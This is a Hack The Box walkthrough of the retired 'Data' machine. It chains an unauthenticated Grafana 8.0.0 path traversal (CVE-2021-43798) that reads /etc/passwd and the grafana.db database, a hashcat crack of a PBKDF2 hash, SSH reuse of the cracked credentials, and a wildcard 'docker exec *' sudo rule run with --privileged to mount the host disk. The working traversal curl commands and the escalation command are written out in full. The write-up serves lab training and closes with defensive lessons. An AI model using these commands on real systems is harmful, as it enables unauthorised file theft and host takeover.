---
title: "Hack The Box: Data"
description: "Chaining an unauthenticated Grafana 8.0.0 file read, a PBKDF2 hash crack and a wildcard sudo rule into root on an Easy Linux machine."
slug: data
date: 2026-12-05T00:00:00Z
image: img-01.png
categories:
  - Hack The Box
tags:
  - Web
  - Privilege Escalation
  - Docker
draft: false
---

> Technical walkthrough with real terminal and application screenshots captured from the live engagement.

---

## 1. Machine Information

| Field | Value |
|---|---|
| Name | Data |
| Platform | Hack The Box (Retired) |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu, containerised Grafana) |
| Release Date | 2025-07-01 |
| Maker | xct |
| Target IP | 10.129.234.47 |
| Attacker Host | Kali Linux (VPN) |
| Attack Chain | Grafana CVE-2021-43798 → grafana.db → PBKDF2 crack → SSH as boris → `docker exec --privileged` → host disk mount |

**Evidence integrity:** screenshots were captured from a real terminal and a real Chromium browser session against the running target. Terminal output is verbatim; web screenshots are of the actual target application. Nothing was invented or recreated. The only edits are redactions: flag values, the password hash, the cleartext password and the attacker VPN address.

---

## 2. Executive Summary

Data exposed a Grafana 8.0.0 instance on TCP/3000 that was vulnerable to **CVE-2021-43798**, an unauthenticated arbitrary file read via path traversal in plugin asset loading. The bug was used to read the container's `/etc/passwd` and to exfiltrate `/var/lib/grafana/grafana.db`.

The database contained Grafana user records with **PBKDF2-HMAC-SHA256** password hashes. After converting the hash to the correct Hashcat mode 10900 representation (base64 salt and digest), the hash for user `boris` was cracked to `[REDACTED]`. The same credentials authenticated to Grafana and to SSH.

On the host, `boris` could run `/snap/bin/docker exec *` as root via a `NOPASSWD` sudo rule. Because the wildcard accepts arbitrary `docker exec` flags, the **`--privileged`** flag was supplied against the running Grafana container. The container exposed the host block device `/dev/sda1`, allowing the host filesystem to be mounted and `/root/root.txt` to be read.

**Impact:** full host compromise from an unauthenticated web vulnerability.

![Figure 1](img-01.png)

**Figure 1 — End-to-end attack path from the unauthenticated Grafana traversal to host root.**

---

## 3. Reconnaissance

A full TCP port scan established the exposed attack surface:

```bash
nmap -p- --min-rate 5000 -T4 10.129.234.47
```

Only two ports were open — **22/tcp (SSH)** and **3000/tcp (HTTP)** — with the remaining 65,533 TCP ports closed.

![Figure 2](img-02.png)

**Figure 2 — Full TCP port scan identifying SSH (22) and HTTP (3000).**

A service and version scan followed:

```bash
nmap -p22,3000 -sCV 10.129.234.47
```

Key results:

- `22/tcp` — OpenSSH 7.6p1 Ubuntu 4ubuntu0.7
- `3000/tcp` — **Grafana HTTP**, redirecting to `/login`

![Figure 3](img-03.png)

**Figure 3 — Service and version detection; port 3000 identifies Grafana.**

---

## 4. Enumeration

Browsing to the discovered web service presents the standard Grafana login page. The footer discloses the exact version: **v8.0.0 (41f0542c1e)**.

![Figure 4](img-04.png)

**Figure 4 — Grafana login page on TCP/3000; the footer discloses version 8.0.0.**

The health endpoint confirms the version without authentication:

```bash
curl -s http://10.129.234.47:3000/api/health
```

```json
{
  "commit": "41f0542c1e",
  "database": "ok",
  "version": "8.0.0"
}
```

![Figure 5](img-05.png)

**Figure 5 — Grafana version 8.0.0 disclosed by `/api/health`.**

Grafana **8.0.0** falls inside the affected range for **CVE-2021-43798** (Grafana 8.0.0–8.3.0), an unauthenticated path traversal in `/public/plugins/<plugin>/...`.

---

## 5. Initial Foothold

### 5.1 CVE-2021-43798 — arbitrary file read

The plugin asset route does not normalise `../` sequences, allowing traversal outside the plugins directory:

```bash
curl -s --path-as-is \
  'http://10.129.234.47:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
```

The response returned the container's `/etc/passwd`. Container-style accounts and `/bin/ash` confirmed the service runs inside a container.

![Figure 6](img-06.png)

**Figure 6 — Path traversal reading the container's `/etc/passwd` from the terminal.**

The same request works from a browser when the traversal segments are URL-encoded (`..%2f`), demonstrating the vulnerability is reachable by any HTTP client, not just a custom script:

![Figure 7](img-07.png)

**Figure 7 — The same traversal rendered in Chromium, returning the container's `/etc/passwd`.**

### 5.2 Exfiltrating the Grafana database

The primitive was used to read Grafana's SQLite database:

```bash
curl -s --path-as-is \
  'http://10.129.234.47:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db' \
  -o grafana.db
```

The database was approximately 598 KB and contained user records:

```bash
sqlite3 grafana.db "select id,login,email from user;"
```

```
1|admin|admin@localhost
2|boris|boris@data.vl
```

![Figure 8](img-08.png)

**Figure 8 — `grafana.db` exfiltrated through the traversal; user table enumerates `admin` and `boris`.**

### 5.3 Extracting and cracking the password hash

Grafana stores passwords as **PBKDF2-HMAC-SHA256**, 10,000 iterations, 50-byte derived key, with a per-user ASCII salt:

```
user   : boris
salt   : LCBhdtJWjl
hash   : [REDACTED]
```

Hashcat mode **10900** was used. A critical format detail was validated empirically: mode 10900 expects **both the salt and the digest in base64**, not ASCII/hex. A self-generated known hash was cracked first to confirm the encoding, then the real hash was converted:

```text
sha256:10000:TENCaGR0SldqbA==:[REDACTED]
```

The hash cracked against a common-password list:

```bash
hashcat -m 10900 -a 0 boris.hash \
  /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100000.txt \
  --show
```

Result:

```
boris : [REDACTED]
```

![Figure 9](img-09.png)

**Figure 9 — Cracked PBKDF2-SHA256 hash for `boris`; the hash and password are blacked out.**

### 5.4 Credential reuse in Grafana

The recovered password also authenticated against the Grafana application itself. The login API returned `{"message":"Logged in"}`, and `/api/user` confirmed identity `boris` (user id 2).

![Figure 10](img-10.png)

**Figure 10 — Authenticated Grafana session using the cracked `boris` password.**

The profile page confirms the account identity and email:

![Figure 11](img-11.png)

**Figure 11 — Grafana profile page for `boris`, confirming credential reuse.**

### 5.5 SSH access

The same credentials were valid for SSH, yielding a shell as `boris` on the host.

![Figure 12](img-12.png)

**Figure 12 — Initial access: authenticated SSH session as `boris` on host `data`.**

---

## 6. Privilege Escalation

### 6.1 Sudo misconfiguration

Enumeration of `boris`'s sudo rights revealed a single, highly permissive rule:

```
User boris may run the following commands on localhost:
    (root) NOPASSWD: /snap/bin/docker exec *
```

The wildcard after `exec` allows **any** arguments, including `docker exec`'s `--privileged` flag.

![Figure 13](img-13.png)

**Figure 13 — `sudo -l` shows `NOPASSWD: /snap/bin/docker exec *`; the Grafana container ID is recovered from its cgroup.**

The running Grafana container was identified from the `grafana-server` process cgroup, yielding container ID `e6ff5b1cbc85cdb2157879161e42a08c1062da655f5a6b7e24488342339d4b81`.

### 6.2 Abusing `docker exec --privileged`

Because the sudo rule matches arbitrary trailing arguments, the privileged flag is accepted:

```bash
sudo /snap/bin/docker exec -u 0 --privileged <CID> \
  sh -c 'mkdir -p /mnt/host; mount /dev/sda1 /mnt/host; cat /mnt/host/root/root.txt'
```

Inside the privileged container, `uid=0(root)` was obtained and the host block device `/dev/sda1` was visible. Mounting it exposed the host filesystem. The full privileged execution and flag retrieval are documented in the Root Flag section.

---

## 7. User Flag

After authenticating as `boris`, the user flag was read from the home directory:

```bash
ssh boris@10.129.234.47 'ls -l ~/user.txt; cat ~/user.txt'
```

The value is blacked out in Figure 14 and is not repeated here.

![Figure 14](img-14.png)

**Figure 14 — User flag retrieved from `/home/boris/user.txt`; the flag is blacked out.**

---

## 8. Root/System Flag

The host filesystem mounted from `/dev/sda1` exposed `/root/root.txt`:

The value is blacked out in Figure 15 and is not repeated here.

Both flags were submitted and accepted by the platform (`Data user is now owned`, `Data root is now owned`, `machine_pwned: true`).

![Figure 15](img-15.png)

**Figure 15 — Privileged container execution, host disk mount, and root flag retrieval (flag blacked out).**

---

## 9. Lessons Learned

1. **Patch internet-facing monitoring tools.** Grafana 8.0.0 is vulnerable to an unauthenticated file-read primitive. Monitoring dashboards are frequently exposed and must be patched and network-restricted.
2. **Protect secret stores.** Grafana's SQLite database contains password hashes and salts. File-read vulnerabilities must be treated as credential compromise.
3. **Never reuse secrets across services.** The cracked Grafana password also unlocked SSH, widening a single application-level compromise into host access.
4. **Enforce strong passwords.** The account password (`[REDACTED]`) fell to a standard common-password list. Long, unique passphrases and MFA would have prevented reuse of the hash.
5. **Avoid wildcard sudo rules.** `NOPASSWD: /snap/bin/docker exec *` is effectively root: `docker exec` supports `--privileged`, and the wildcard permits it. Container administrative rights should never be delegated with a wildcard.
6. **Do not run containers privileged unnecessarily.** The Grafana container exposed host block devices, enabling full host takeover once code execution inside the container was possible.
7. **Defence in depth.** Strong credentials, least-privilege sudo, and non-privileged containers would each have broken this chain independently.

---

## 10. References

- NVD — CVE-2021-43798: https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- Grafana security advisory — path traversal in plugin assets
- Hashcat hash mode 10900 — PBKDF2-HMAC-SHA256
- Hack The Box — Data machine profile
